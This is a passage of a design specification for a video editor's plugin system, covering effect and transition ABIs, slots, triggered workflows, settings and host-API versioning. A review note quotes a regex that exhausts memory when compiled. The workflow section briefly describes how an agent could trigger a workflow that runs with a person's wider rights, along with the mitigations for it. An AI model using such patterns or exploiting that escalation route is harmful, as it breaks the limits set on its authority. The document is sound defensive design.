| `effects`, `transitions` | content | `fin-core` ParamSpec; the stage ABI (pl §10.4; `fin-plugin-api::stage_abi` fixes its header and seed) | validated by `naga` at install; used through `plugin.pin` and `effect.add` with the qualified kind (pl §10.4); a pack transition through the two-input form of pl §10.4's 2026-11-23 note (provisional); bare `crossfade`, `dissolve` reserved (`RESERVED_TRANSITION_KINDS`) | low | **designed**, 8H |
| `luts` | content | media §5.1 | a LUT file referenced by the built-in `lut` effect, pinned by hash | low | **designed**, 8H |
| `audioProcessors` | code | pl §10.2 | a job that renders a processed copy as a new audio asset | `media:read`, `gpu` | **designed**, 8H |
| `codecBackends` | code | media §6.5's process protocol | listed in the capability report; chosen by capability, never by name (media §9.2) | `media:file` (high) | **designed**, 8H |
| `matteProducers` | code | pl §10.3 | `matte.run` in a job; the host encodes a `matte` asset | `media:read`, `gpu` | **designed**, 8H |
| `importers`, `exporters` | code | §3.11 | — | `media:file` | **cut**; redesigned in §3.11 (gap G4) |
| `embedders` | code | pl §8.6 | — | `net` | **cut**, after v1 (gap G7) |
| `masks` (key fixed by its plan) | content | `fin-core` model: an item's list of masks (matte asset, shape, track matte) | a pack mask kind in an item's mask list | low | **decided** (arch D47), not built; U2 stage 1's model bump where it can, otherwise its own additive step |
| `generators` | content | `fin-core` model: a generator item kind; the stage ABI (below; no picture input, seed the item's stored `seed`: pl §10.4, 2026-11-23, provisional) | a generator item whose pixels come from a pack shader (titles, visualisers, backgrounds; §14.0 design addition 2) | low | **decided** (arch D47, D48); the item kind is in model v9 (#314, riding the breaking schema 8 → 9 step: owner, 2026-11-23), creation and drawing 8H |

- **`analyzers`.** *Decided (owner, 2026-11-19; arch D47):* the artifact kinds an analyzer writes are publisher-qualified names, not `fin-core`'s closed `ArtifactKind` (as built, and in §3.14's analysis protocol). Design: the kind grammar and how a reader treats a kind it does not know, in the 8C plan. **As built (2026-11-22, #313):** `ArtifactKind` is no longer closed: built-in kinds stay bare and reserved (`BuiltinArtifactKind`), a pack's kind is `@<publisher>/<name>:<kind>`, produced only under the pack's own id, and the id `ar:<kind>:<hex16>` is parsed from both ends (pl §8.1). The analysis protocol opens with the type (`ArtifactOut.kind`, `AnalysisFind.kind`, `AnalyzeRun.artifact` and the manifest all use fin-core's `ArtifactKind`/`ArtifactRef`; `ANALYZE_KIND_VERSION` stays 1). A kind whose pack is not installed is an opaque cache entry (listed, counted, served by ref, evicted, checked only to be a JSON object; since #451 a committed copy also matches its analyzer's `artifactSchema`); a pack reads built-in kinds and its own, never another pack's (*decided, owner 2026-11-23, #452*; revisited with shareable kinds or a permission when a second pack needs one); a manifest naming a pack kind requires `field:analyzers[].artifact.qualified` (pl §3.4). **Design (2026-11-23, #451; built):** a pack declares the format of each kind it makes: the analyzer making a pack kind carries **`artifactSchema`**, in 8B's schema subset (required for a pack kind, refused for a built-in, equal with the same `kv` across one manifest's analyzers of a kind; its `kv` is the schema's version), checked at install and, against every copy the host commits, at commit (`PLUGIN_OUTPUT_INVALID {reason: schema, rule: artifactSchema, problems, truncated}`); a pack kind's commit without the schema is the host's mistake (`INVALID_REQUEST {reason: artifactSchema}`). The subset has no `null`, no unions and no free-key maps (a map is an array of records). Entries adopted at open and opaque entries stay unvalidated. The field's id is `field:analyzers[].artifactSchema` (pl §3.4, §8.1).
- **`generators`.** *Design (2026-11-23, #314; model built with schema 9):* the item kind exists in model v9 as a structural member: `{kind: "generator", generator, params?, sourceIn?, seed?}`, id prefix `gen`, `generator` a qualified `@<publisher>/<name>:<kind>` or a reserved bare name (pl §10.4). It rides the breaking 8 → 9 step because generators are edited like every item (ripple and overwrite edits move known items, which an older reader skipping the op would get wrong). Creating one from a client and editing its params are `INVALID_OP {reason: notYet}` until 8H pins its pack; it renders `LAYER_UNAVAILABLE {reason: notYet}` until then. Host feature `model:item.generator`.
- **`transitions`.** *Decided (owner, 2026-11-19; arch D47):* a transition is a kind name plus parameters, rendered by a two-input shader ABI. As built `TransitionKind` is the closed `crossfade | dissolve` and a transition has no params, so pack transitions have no place in the model yet. Design: `Transition.params`, keyframing and the two-input ABI, in the 8H plan. **As built (2026-11-23, #314; model v9):** `Transition.kind` is a kind name (`TransitionKindName`: the built-ins `crossfade` and `dissolve`, a pack's `@<publisher>/<name>:<kind>`, or another bare name kept as a later built-in) and `Transition.params` is sparse (`{<name>: ParamValue}`, at most 64, none for a built-in, no keyframes). It rides the breaking 8 → 9 step because `track.restore` and `timeline.restore` embed transitions (an older reader skipping such a restore would lose the track). Until 8H a client `transition.set` of a non-built-in kind is `INVALID_OP {reason: notYet}`, and both compositors draw it as a cut at the midpoint with `LAYER_UNAVAILABLE {reason: notYet, transition}`. 8H keeps the model and replaces the refusal by the pinned-spec lookup. Host features `model:transition.params`, `model:transition.kind.qualified`. **Design (2026-11-23, #315; for 8H to confirm):** the two-input ABI is pl §10.4's 2026-11-23 note, provisional (bindings 1 and 2 the outgoing and incoming sides by role, every pass `Same`, `progress` the record's `curve` of the raw position at reserved offset 36, the window's `duration` at 40); the built-in `crossfade` and `dissolve` are reserved bare kinds (`fin-plugin-api` `RESERVED_TRANSITION_KINDS`); a pack kind is video-only; its oracle is the software-adapter GPU render, as for pack effects.
- **`effects`.** *Superseded (owner decision 2026-11-19, arch D48):* the "WGSL ABI" of media §5.1 (`fn effect(uv, src)`) is not the public ABI; the stage ABI below is.

**Effect ABI 2 (new, closes G3).** ABI 1 stays as it is. ABI 2 adds, behind `"abi": 2` in an `effects` entry: (a) up to 4 **auxiliary textures**, sampled per frame at the item's source time by the nearest-frame rule (media §10.2); (b) up to 4 **passes** with host-owned ping-pong targets. The kernel still owns every binding, target and sampler; the WGSL still cannot name a resource the ABI did not give it.

*Superseded (owner decision 2026-11-19, arch D48):* the only public effect ABI is the **stage ABI the built-in effects use** (multi-pass, with the pixel scale and input textures beyond the source today; its public form adds time, a seed and output larger than the layer, which no built-in has yet). The narrower `fn effect(uv, src)` form (ABI 1) and ABI 2 as specified in this section are superseded by it; the two texture modes below stay the design for where an input's data comes from (§14.0 answer 9's derived asset). As built the stage ABI is internal to `fin-compositor` (`stages`: a fragment entry with its uniform block, the picture it reads, further input textures in order, several passes, each with its own pass size); pixel scale exists only as `StageContext::axis_scale`, and frame time, seed and output larger than the layer are not in it. No effect ABI is public until 8H. Design: the stage ABI's public form (bindings, the time and seed inputs, growth beyond the layer, limits) and its `naga` checks, in the 8H plan.

Where the auxiliary data comes from decides whether the effect travels, and an artifact id cannot be the answer: artifacts are a server-local, evictable cache, are not project state, and their ids include the runtime class and the input fingerprint, so another machine's re-analysis may have another id (pl §3.9, §8.1). An entry therefore declares one of two modes per texture:

| Mode | The item's params hold | Travels | Use |
|---|---|---|---|
| `asset` | a **project asset** (a `matte`-like luma or field video in `assets/`, written once by a job, as owner decision 3 did for mattes, pl §10.3) | yes; renders the same everywhere without the plugin | masks and fields that may leave the machine |
| `artifact` | a **recipe**: analyzer id and version, model hashes, params (never an artifact id) | no: each machine regenerates it, so the analyzer must be installed there, and results agree only within the analyzers' tolerances (pl §8.1 "compared with tolerances") | data that must not travel, such as the beautifier's face data (`archive/beautifier/PORT.md` rule D12) |

`artifact` mode is the **one stated exception to §4.1**: such an item renders only where its recipe can be run, preflight reports `ARTIFACT_MISSING` by item with the analysis to run as its `fix`, and the picture may differ between machines within tolerance. An effect entry says which mode each texture uses, the install plan and the inspector show it, and export refuses rather than render without the data. Whether that exception is acceptable is §14 question 9. **Both modes change the `fin-core` model**, which no bump planned so far covers: the input binding is not a ParamSpec, so `Effect` gains an optional `inputs` map (texture name → an asset id or a recipe), and `asset` mode needs an asset kind for field data beside `matte` (as mattes did, pl §10.3). ABI 2 therefore takes a model version of its own, the next free one when it merges (the owner's bump-per-change rule, §3.7), with upgrade steps and goldens like every bump. The plan is written with 8H (pins) and 8C (artifacts and recipes) as inputs.

### 3.4 Generation

| Key | Kind | Schema owner | How the host uses it | Permissions, risk | Status |
|---|---|---|---|---|---|
| `providers` | code | `fin-plugin-api` (catalog as data, pl §9.1) | `provider.estimate|submit|poll|cancel|fetch|find`; paid-call safety (pl §9.2); brokered egress with `ModelGateway` grants (pl §9.3) | `net` (origins), `secrets` (brokered; `raw` is high) | **designed**, 8G |

### 3.5 Templates and presets

| Key | Kind | Schema owner | How the host uses it | Risk | Status |
|---|---|---|---|---|---|
| `fontCatalogs` | content | `fin-fonts` | merged into the server catalog; cannot shadow (pl §4.2) | low | **built**, 1.0 (8A) |
| `captionStyles` | content | `fin-core::captions` | `plugin.content.get`, `fin style add --from @pub/pack:<name>`, copied into the project | low | **built**, 1.0 (8A) |
| `formatTemplates` | content | `fin-media` `FormatTemplate` (`export/template.rs`, 6E plan Decision 2) | `plugin.content.get {kind: formatTemplate}`, `fin render --template @pub/pack:<name>`; resolved and **copied into the render's params** | low | **built**, host API 1.3 (6E Task 2b); a template that sets `video.encoder` needs 1.6 (6E Task 32) |
| `lottieTemplates` | content | `fin-core` slot schema (core §5.7) | added to a project as an asset; `media.templateCheck` (media §11.1) | low | **designed**, 6D and sub-project 11 |
| `exportPresets` | content | new, on `FormatTemplate` | a named `{template, range rule, file-name pattern, loudness override}` for `fin render --preset`; no path, no destination outside `workspace/` | low | **designed** by name only (pl §4.2); shape **new**, sub-project 11 |
| `qaProfiles` | content | sub-project 10 | the QA gate's thresholds (arch §11) | **medium: gating content** (§4.7), since D14's `auto` merge needs the gate to pass | **designed**, sub-project 10 |
| `duckingRules` | content | `fin-core::compose::duck` (media §8.5) | compiled to gain keyframes at edit time | low | **designed**, 8D |
| `editPresets` | content | new, in `fin-core::compose` | a named stack applied by a builder into ordinary ops: effect chains (visual or audio, kernel kinds or pinned pack kinds), transition defaults, caption timing | low | **designed** by name only; shape **new**, 8H and sub-project 11 |
| `profiles` | content | `fin-plugin-api` (§4.7) | a switchable fragment of customisation values, offered to people and never applied by installing | low; medium when it names agent-facing defaults | **new**, 8I |
| `suggestions` | content | `fin-plugin-api` (§4.5) | `{values, names}` a pack proposes for the person's `user` layer: listed in the install plan, written only for the entries the person ticks, never applied by installing or updating | as `profiles` | **new**, 8I |

**The export-preset and edit-preset shapes** are sketched here because arch §14.2 names them and no document defines them. Each gets its schema in the plan of the batch that consumes it.

### 3.6 Hooks

Built (7F): the events of arch §10 except `PreOp`/`PostOp`, in the `plugin` layer, ordered by plugin id then manifest order (agent §9.1). One thing changed, by owner decision of 2026-11-15 (§14 item 16): **a plugin's handler on a blocking event fails closed** on a crash, a hang or a bad reply, with a typed error and fix text, and **a handler that is only advisory opts out with `onTimeout: allow`**. **Built** (`f9d96ae2`, review `fd8c6da9`, with the `PreRender` change): `HookContribution` is `{event, handler, timeoutS, onTimeout?}` (`onTimeout` needs host API 1.3, `fin-plugin-api` `manifest/contributes.rs`), and a plugin handler that names none blocks on a failure on every blocking-before event (`HookEvent::plugin_default_on_timeout_blocks`, `failsClosed` in `hooks/engine.ts`). This reversed 7F Decision 3's allow-by-default for plugin hooks. §4.6 says why a guard needs it. Two consequences for customisation: a plugin's `Notification` or `Approval` handler with brokered `net` is the way to route to a phone or chat service (agent §9.2), and a hook's `context` text reaches a model, so §6.3 applies to it.

### 3.7 Extension slots (un-cut; gap G5)

Arch §14.2: "typed data validated in Rust against plugin JSON Schema". Pl §1.3 cut it. Deep customisation needs it: without slots a plugin has nowhere in a project to keep its own per-item or per-timeline data (a publish plugin's title and tags, a beautifier's per-face choices), and inspectors (§5.3) have nothing of the plugin's to edit.

- **Contribution:** `slots: [{name, on: project | timeline | track | item | asset, schema, maxBytes ≤ 16384}]`; `schema` is the same restricted JSON Schema subset command arguments use (pl §4.2, 8B Decision 13), checked by one pure checker that `fin-core` (replay, `fin-wasm`) and `fin-plugin-api` (install) share. *As built (audit PLUG-8, Batch W part 2):* it lives in the leaf crate `fin-schema-subset`, which links no other Finisher crate (a `check-crate-deps` rule), so `fin-core` can call it at replay without a cycle; `fin-plugin-api` re-exports it as `schema_subset`. Its compile budgets (pattern count, automaton bytes per pattern and in all) apply only where a schema is admitted (install and `plugin.pin`, `CompiledArgs::new`), never at replay (`CompiledArgs::pinned`): the sizes they measure belong to the `regex-automata` version, and a project that replayed once must replay under every later one. Replay still checks the subset, each pattern's syntax, its 1 KiB length and its **expanded size** (repetitions multiplied out, literals by their bytes, classes by the UTF-8 length of their ranges; at most 100,000, `MAX_EXPANDED`), none of which depend on the engine's sizes; the expanded size is checked at pin too, so a pinned pattern always passes it. A 32 MiB automaton cap per pattern at replay (512 times the pin's) is only a memory backstop. *Review (Opus 5.5 high):* replay first had no limit at all, and `(?:(?:a{1000}){1000}){4}` compiled to 270 MB. `CompiledArgs::pinned` has no production caller until slots land (8H); its tests stand in for replay until then.
- **Identity:** `@publisher/name:<slot>`, as effect kinds are qualified (pl Decision 30).
- **Ops:** two generic primitive ops in `fin-core`, `slot.set {target, slot, value}` and `slot.remove {target, slot}`, one module each, with inverses and footprints. They are kernel ops over *any* slot, so D24 holds: a plugin defines data, never an op.
- **The schema travels with the project:** a slot is usable only once its plugin is pinned (`plugin.pin`), and the pin stores the slot schemas in `Project.plugins` beside the effect ParamSpecs (pl §3.9). Validation is therefore identical on every machine whether or not the plugin is installed, and slot data survives its plugin's removal.
- **Opaque to eval:** the kernel never reads a slot's value when it evaluates, lays out or renders. A value reaches a picture only as an effect param, set by an ordinary op.
- **Caps:** 16 KiB a value, 1 MiB of slot data per pinned plugin per project (`SLOT_TOO_LARGE`).
- **Schema version:** slots are a model change, so by the owner's **"bump per change"** rule (2026-11-09; review batch J and 6B-1 Task 11) they take the next free model version when they merge. No number is reserved here: the one reserved for pins and mattes has already moved from 3 to 7 as other changes landed first (pl §3.9), and moves again if another does. Folding slots into the pins-and-mattes bump would be an exception to that rule (§14 question 5).

### 3.8 Commands, menus and keybindings

- **Commands** are §3.2's. Two additions, both data: a command may declare `category` and `icon` (a name from the host's icon set) for palettes and menus, and `input: none | selection` so a client can bind the current selection to arguments by name (`item`, `range`, `timeline`), ids only.
- **`ui.menus`** and **`ui.keybindings`** (§5.5) place commands in the palette, context menus and toolbars, and bind chords. They are content: a keymap pack is a content pack.
- **Two registries, both exported.** Plugin and kernel `fin` commands are the server's command registry (`packages/contracts/registry.json`, agent §7.2). The shell's own actions (`timeline.clip.split`, `transport.play`) are a second, client-side **action registry** that sub-project 9 exports the same way (§5.11). A keybinding or menu entry names either `plugin:<id>/<cmd>` or an action id.

### 3.9 Workflows and automation

A **workflow** is a named, declarative sequence of commands and jobs with typed parameters: deterministic glue, where a saved prompt (agent §6.4) is a brief to an agent.

- **Contribution:** `workflows: [{name, title, params, steps: [{run: "<command name>", args, on?: {fail: stop | continue}}], triggers?: [{event, match?}]}]`. A step names a kernel command or one of the *same plugin's* commands; arguments may reference parameters and earlier steps' declared outputs with a closed expression form (paths and comparisons only: no loops, no functions).
- **Steps are server-side calls.** A step names an RPC-level command of the exported registry whose work is the server's (`packages/contracts/registry.json`, agent §7.2), or one of the same plugin's commands. `fin` commands that do client-side work (path arguments, file reads, agent §5.6) are not steps.
- **Run by a principal:** `workflow.run {projectId, name, params}` runs every step as a call of the caller, through the same chain. Its registry name is `workflow:<id>/<name>`, so rules can match it. An agent may run one within its rules; the workflow can do nothing the agent could not do step by step.
- **Triggered workflows are automation, and are human-enabled:** a trigger (`JobDone`, `BranchReady`, `PostRender`, a library stage finishing) fires only where a person enabled it for that project (`workflow.enable`, human-only, audited). It then runs under a credential the server mints for that run (below), writing only to a **new branch** made for the run, never to `main` or a protected branch (D14). Limits are in §6.4.
- **The automation actor is an `agent` principal, so 7B and 7F apply to it as built.** A triggered run gets a session-less `agent` credential minted by the server, as 7F mints a hook's `fin` credential (agent §9.2: `Credentials.mintWithId`, a label, short expiries, revoked at the run's end), labelled `automation <workflow>` and audited with `enabledBy`. Nothing about rules or hooks changes: command rules already bind every `agent` principal, hand-minted ones included (the managed, user and local layers and a trusted project's rules, agent §7.2; `agent/rules.ts`), hooks default to `principals: agent` (agent §9.1), and a session-less agent credential that meets an `ask` already gets `APPROVAL_REQUIRED` (agent §7.3). So **an `ask` fails the step** (`WORKFLOW_STEP_FAILED {code: APPROVAL_REQUIRED}`): nobody is there to answer.
  - **Scopes:** the `draft` mode's set (agent §6.1) without `agent.run` (an automation never starts or drives a session), plus `jobs.submit` for exactly the job kinds its steps name (as built, `draft` holds no `jobs.submit` yet), ∩ the enabling person's rights at the time of each run, ∩ the plugin's grants where a step is a plugin command. A content-only workflow has no grants and needs none: its steps are kernel commands under those scopes. Never a human-only scope. Its branch reach is the one branch made for the run.
  - **What is new** (§11): a second maker of agent credentials (`local:automation`, beside 7F's `local:hooks`) and the `jobs.submit` scope for the named kinds. The 8L plan fixes the rest.
- **Only ids flow between steps, and a plugin's workflow never exceeds the plugin.** A step's output that a later step may reference is a declared, typed id (a branch, an item, an asset, a job) that the server resolves and reach-checks; text or values a plugin step returns never become a kernel step's arguments. In a code plugin's workflow every step, kernel ones included, runs with that plugin's grants intersected, so a plugin without `project:write` cannot ship a workflow that writes.
- **A trigger carries ids, never instructions.** An agent can cause the events a workflow is triggered by (a job ending, a branch becoming ready), and the run then has the enabler's rights, which may exceed that agent's. So a triggered run binds only server-resolved ids from its event (project, branch, job, asset) to step arguments, never text or values an event's payload carries, and it does what the person enabled, on its own new branch. A trigger for a workflow nobody enabled in that project is ignored (`WORKFLOW_NOT_ENABLED` to a caller who asks). That an agent can *cause* an enabled workflow to run is a residual (§13).
- **Kind:** content when every step is a kernel command; otherwise it ships in the code plugin whose commands it uses.
- **An enabled workflow cannot change under the person.** A content pack may update automatically when nothing widens (pl §5.3), and a content pack has no permissions to compare, so an update could rewrite the steps of a workflow a person enabled and widen the job kinds it may submit, to run unattended with no plan shown. So `workflows` are behaviour-changing content (§4.7): an update that adds or changes one is never automatic and shows its diff. And `workflow.enable` **pins** `{id, sha256}`: the steps, the triggers and the `jobs.submit` kinds are read from the pinned content; a workflow whose content no longer matches stops firing (`WORKFLOW_CHANGED`, in `server.status`) until a person enables it again, seeing the difference.
- **Status:** **new**, batch 8L, not a v1 gate (§14 question 8).

### 3.10 Project, export and QA profiles

"Profile" is used for three things in earlier documents; this document fixes the words:

| Word | Meaning | Where |
|---|---|---|
| **QA profile** | thresholds of the QA gate (arch §11 "QA profiles are presets") | `qaProfiles`, §3.5 |
| **Export preset** | a format template plus how to run it | `exportPresets`, §3.5 |
| **Profile** (customisation profile) | a switchable fragment of customisation values: defaults, aliases, UI choices, a plugin allow- or deny-list | `profiles`, §4.7 |

A "project profile" is a customisation profile selected for a project (§4.7). No fourth concept is added.

### 3.11 Importers, exporters and publish targets (gap G4)

Arch §14.2 lists importers and exporters; pl §1.3 cut `importers`. All three need a file in or out, and no warm kind has files (pl §3.5), so they share one new **cold** kind:

- **`fileCommands: [{name, title, direction: import | export | publish, accepts | produces: [media types], args}]`**, run as a `plugin.file` job in 5C's job directory with `in/` and `out/` (pl §3.5).
  - `import`: the host places the chosen file in `in/` (a person chose it; an agent may name only a file in its workspace, agent §5.6); the plugin returns a transaction, committed as a command's is.
  - `export`: the plugin gets a snapshot and writes interchange files (subtitles, an EDL, another editor's project) to `out/`; the host validates copies (pl §3.5) and places them under `workspace/…/exports/`.
  - `publish`: the host places a finished export in `in/`; the plugin sends it through brokered egress (`net`, `secrets`). For agents it opens an approval of kind `plugin` (agent §7.3), since it leaves the machine.
- **Status:** **new**; after 8C (the first cold plugin kind) and 8G (secrets in the broker). After v1 unless a v1 feature needs one.

### 3.12 Settings

- **Contribution:** `settings: [{key, type: bool | int | number | string | enum | secretRef, default, min?, max?, values?, title, description, scope: [workspace, user, project], agentVisible?: false}]`; `title` and `description` are message keys (arch §17.1). A `secretRef` names one of the plugin's declared `secrets` and never holds a value.
- **Identity:** `@publisher/name:<key>`. A plugin reads only its own keys.
- **Project scope is opt-in and narrow.** A key is settable from a project file only if its entry lists `project` in `scope`, and a `secretRef` never may (a travelling file could otherwise choose which secret, and so whose account, a plugin bills). The install plan lists the keys a project file may set, and the project's trust screen shows each one it does set (§4.6).
- **Delivery:** the values resolved for the call's project (§4.2) arrive in `PluginContext.settings` in each job's `start.extra` (pl §3.4), at most 64 KiB; there is no host call and no restart. A plugin never learns which layer a value came from.
- **Editing:** people only (`settings.admin`, human, cp §4.5), through `customise.set` (§4.8), the console, and in sub-project 9 a page generated from the schema. No custom settings UI exists or is needed.
- **Kind:** content or code. **Status:** **new**, 8I.

### 3.13 Themes and UI

All **new**, batch 8K for the contract and the server half, sub-project 9 for rendering; all `preview` until a client renders them (§3.14). The schema owner of every row is `fin-plugin-api` (the manifest types and the closed vocabulary), with the token and zone tables it references owned as noted. They sit under `contributes.ui`, one key per surface (`"ui": {"panels": [...]}`), and each is its own contribution kind named by its row (`ui.panels`). *As built (audit PLUG-6, Batch W part 2):* that key shape and the ten kinds are in `fin-plugin-api`'s `ContributionKind`, unconsumed (`PLUGIN_CONTRIBUTION_UNSUPPORTED` names the `ui.<surface>`), with `fileCommands` in place of the cut `importers`.

| Key | Kind | Also owned by | Host calls and RPCs | Permissions, risk | Detail |
|---|---|---|---|---|---|
| `ui.surfaces` (`statusItems`, `badges`, `toasts`, `panes`) | content; code when it has a state document | — | `plugin.ui.contributions`; `plugin.ui` job (`ui.render`); host calls `ui.state.set`, `ui.notify`; buttons use `plugin.command.run` | none of its own; a button needs what its command needs; low | §5.3, §5.4 |
| `ui.inspectors` | content | `fin-core` ParamSpecs, slot schemas | the client's ordinary ops (`param.set`, `keyframe.*`, `slot.set`) | none; low | §5.3 |
| `ui.overlays` (`timeline`, `preview`) | content | `fin-core::analysis` mark projections (8C) | the analysis reads of 8C, windowed | `media:read` or `project:read` as the artifact needs; low | §5.3 |
| `ui.railItems` | content | sub-project 9's zone table | — | none; low | §5.3 |
| `ui.menus`, `ui.keybindings`, `ui.keymaps` | content | the command registry and sub-project 9's action registry | resolved by a pure function; `plugin.ui.contributions` | none; low (a keymap is shown in the install plan) | §5.5 |
| `ui.themes` | content | sub-project 9's token table | — | none; low | §5.6 |
| `ui.layouts` | content | sub-project 9's zone table | — | none; low | §5.7 |
| `ui.panels` | content; code when it has a backend | — | `plugin.ui.open`, `plugin.ui.call` (the bridge, §5.9); `plugin.ui` job (`panel.call`) | each bridge method needs the permission §5.9 names; **medium at least; high where a client cannot confine the frame's navigation** (§5.8) | §5.8, §5.9 |

### 3.14 Versioning, in one place

- **One number.** `hostApi` (semver; 1.6.0 as built, pl §3.4: 1.1 `commands`, 1.2 `hooks`, 1.3 `formatTemplates` and `hooks[].onTimeout`, 1.4 `analyzers`, 1.5 model schema 8 (`asset.update`, 7G Task 9), 1.6 `formatTemplates[].video.encoder` (6E Task 32)) versions host methods, contribution kinds, the declarative UI vocabulary, the panel bridge and the model vocabulary alike. A second number for UI would let the two drift.
  - *Superseded (owner decision 2026-11-19, arch D39):* the single linear `hostApi` number stops versioning everything. Each catalogue row of §3 gets a **feature id** (§3.1); a manifest declares the features it requires, the host announces the ones it has, and semver majors remain for removals. A model schema bump no longer forces a host-API bump: model steps are additive or breaking under arch D39 and are not taken as host-API minors. As built, `hostApi` with `contribution::FEATURES` (kinds and one field, keyed by minor) and `MODEL_SCHEMAS` (a schema per minor) is what runs, and the bullets below describe it. Design: the feature ids, the manifest field that lists them, the host's announcement, and how the `hostApi` ranges of 1.x manifests map onto features, in the plan that builds arch D39's host-API features.
  - **Design (2026-11-21, #300; built):** the rules. (1) **Ids:** `<area>:<name>`, area `[a-z]+`, name `[a-z][A-Za-z0-9.\[\]]*`, at most 96 bytes; areas `kind:`, `field:`, `call:`, `model:`, `wire:` (§3.1's table; an unknown area parses); `kind:` and `call:` ids derive from the key or method name; never reused or renamed. (2) **The manifest key** `requires` lists ids, order free, each once. Present (even empty), it must list every derivable feature the manifest uses (each `kind:`, the 1.0 kinds included, and each `field:` set), else `PLUGIN_MANIFEST_INVALID {path: /requires, reason: featureUndeclared, features}`; `call:`, `wire:` and `model:` ids are voluntary; `hostApiTooLow` does not apply. Absent, the manifest is a legacy 1.x one, checked exactly as before by `hostApi` and `hostApiTooLow` over the frozen `LEGACY_MINORS`. (3) **The range** is still matched in full against the host, which stays **1.6.0 for the rest of 1.x**: an additive step adds an id, never a minor (this supersedes Decision P3 and the model rows below); a removal is 2.0. (4) **Refusal:** a required id the host lacks is `PLUGIN_HOST_API {range, host, missing}` at validation, no new code; an unconsumed kind's `PLUGIN_CONTRIBUTION_UNSUPPORTED` names its `feature`; at run time a method the host does not serve is `INVALID_REQUEST {method, feature, reason: featureMissing}`, and unlisted calls are not gated. (5) **Announcement:** `PluginContext.features`, the same set validation uses (only what the host serves; typed but unserved methods wait in `PENDING_FEATURES` with their batch), read by `has_feature` / `hasFeature`; no model schema is announced. `requires: null` is a schema error, not a legacy manifest. (6) **Effect kinds** reserved later bind only a manifest requiring the feature that adds them (`effect_kinds::RESERVED_EFFECT_KINDS` rows are `(Option<feature>, kind)`; today's seven bind every pack). (7) **The SDK surface gate** (`public-api.json`): a new entry names a host-table feature id no earlier entry names, or a higher major; host APIs never decrease (the landed 1.4.0 entry is kept); every entry at the host's major is held to the current table (a feature leaves it only at a higher major, so two entries appended on one branch are both checked), and an entry of an older major is exempt, so a landed entry naming a feature a later major removes stays valid. `MODEL_SCHEMAS` and `model_schema` are removed; the Batch W part 2 lines below about them describe what was built before.
- **Minors are taken at merge, in landing order.** Pl says `job.submit` (8C) "takes the next minor"; the owner has since decided that `formatTemplates` becomes consumable in 6E, also a minor. **Decision P3:** no batch reserves a number; each takes the next minor when it merges, `consumable(hostApi)` is updated in the same commit, and a manifest states the lowest host API it needs.
- **Additive within a major.** A minor adds methods, kinds, optional fields and enum values the SDKs already tolerate (pl §3.4: an unknown message type from a newer host is dropped and logged). Removing or changing anything is a major.
  - *Suspended for 1.x until sub-project 11 (owner decision 2026-11-16, D5):* host API 1.x and the model contract are **pre-release** until sub-project 11 publishes the SDKs, so breaking changes inside 1.x are allowed and each is listed in the changelog below. Before sub-project 11: tolerant enum decoding, with the model vocabulary part of `hostApi`; an exported `SCHEMA_VERSION`; and a change in an op's meaning is a new op or mode, never a reinterpretation of an existing op's records (upcasters only rewrite shapes, sp4 §3.2). The rule above applies from the first stable release.
  - *As built (Batch W part 2, audit PLUG-1):* `fin-plugin-api` `contribution::MODEL_SCHEMAS` lists the minor where each model schema began (1.4: schema 7); a minor that bumps no schema adds no row, and `model_schema(table, minor)` answers what a host serves. A model schema bump takes the next minor and a row there in the same commit (a test fails one that does not), and a plugin that needs what a bump adds declares that minor. The Rust SDK reads a snapshot of a newer schema than its own fin-core by **whole model entities**: each item, track, timeline, asset, bin and caption style is decoded on its own with the SDK's fin-core, innermost first, and one that does not decode is set aside whole into `Snapshot::unknown()` (its JSON pointer and its JSON as sent). An entity is never kept in part (an item with one of two keyframes, an effect without one of its params) or mapped to a known value; a value outside every entity is `PLUGIN_PROTOCOL {reason: snapshotVocabulary}`, and a snapshot of the SDK's own schema stays strict (`snapshotJson`). **A partial project is opt-in:** `Snapshot::project()` refuses one (`snapshotPartial`, with the pointers and a fix), and `partial_project()` returns it. In a partial project a reference to a set-aside entity names nothing, and positions are not the host's: a list that lost an entry is shorter, so an index read from it for `track.add {index}`, `track.move {index}` or `effect.move {to}` is off by the entries set aside before it; `Snapshot::host_index(list, index)` translates one, and ops that name ids need nothing. fin-core's types and its strict decoding are unchanged. *Review (Opus 5.5 high):* the first build set aside the innermost list or map entry, which kept a changed item in part and shifted positions; whole entities replaced it. Chosen over an `Unknown` variant on fin-core's enums, which would have loosened fin-core's own decoding, needed an arm at every match in the engine and, with `#[serde(other)]`, lost the value; and over down-converting snapshots per schema, which needs a downcaster per bump and has no faithful older form for a new kind. The TypeScript SDK reads JSON and is unaffected. The hook protocol carries the session's harness and mode as its own `HookHarness` and `HookMode` (a known value, or a newer host's string kept as sent), so a new harness does not fail an older Rust plugin's hook decode and with it every blocking hook it guards; fin-core's `Harness` and `AgentMode` stay closed. The analysis protocol's `ArtifactKind` stays closed: a plugin receives a kind only as one it named itself, its analyzer's declared output (`AnalyzeRun.artifact`, from its own manifest) or the kind it asked `analysis.find` for, so a newer kind reaches only a plugin built to know it; and the kinds an analyzer writes are checked against the host's, where an unknown one is a refusal, not data to tolerate. In the other direction both SDKs stamp a command's ops with their model schema (`CommandOut.schemaVersion`); the host reads it from the raw result before decoding the ops, accepts its own schema and an older one whose steps up are identities for client ops (CORE-3's rule), and refuses any other as `PLUGIN_TX_INVALID` with `SCHEMA_VERSION` and the fix "rebuild the plugin against this host's SDK" (for a schema newer than the host's, "update Finisher to model schema N, or use a version of the plugin built for model schema M", #720), even when the ops hold an op or value it cannot decode. A transaction without `schemaVersion` is read as the host's own schema. That a plugin's declared `hostApi` may admit a host older than the schema it stamps is open (Gitea issue #10). `SCHEMA_VERSION` is exported to TypeScript (CORE-3); the op-semantics rule is sp4 §3.2's (CORE-5).
  - *Superseded in part (owner decision 2026-11-19, arch D45):* the host **upcasts ops written by an older plugin** to its own schema, instead of accepting only an older schema whose steps up are identities (`fin-core` `upgrade::client_tx_upgrades` over `CLIENT_TX_IDENTITY_FROM`, called from `fin-node` `plugin_calls.rs`) and refusing the rest. Reads stay as built: an older plugin is served by its SDK's whole-entity snapshot handling above, so no downcaster is added. An op no step can upcast is a breaking step under arch D39, refused with an error that names both versions. The public Rust surface becomes a **curated, named re-export** of `fin-core` types (`fin-plugin-sdk` re-exports `fin_core` whole today), guarded by a gate that fails when the public set changes without a recorded host-API feature or major; there is no second copy of the model. Together these make §7.5's one-major-back promise hold for writes as well as reads. Until the plan that builds arch D45 lands, the identity rule above is what runs. Design: the client-op upcaster table (one entry per schema step, identities as trivial entries, shared with the mobile client's ops), the curated set and its gate, in that plan.
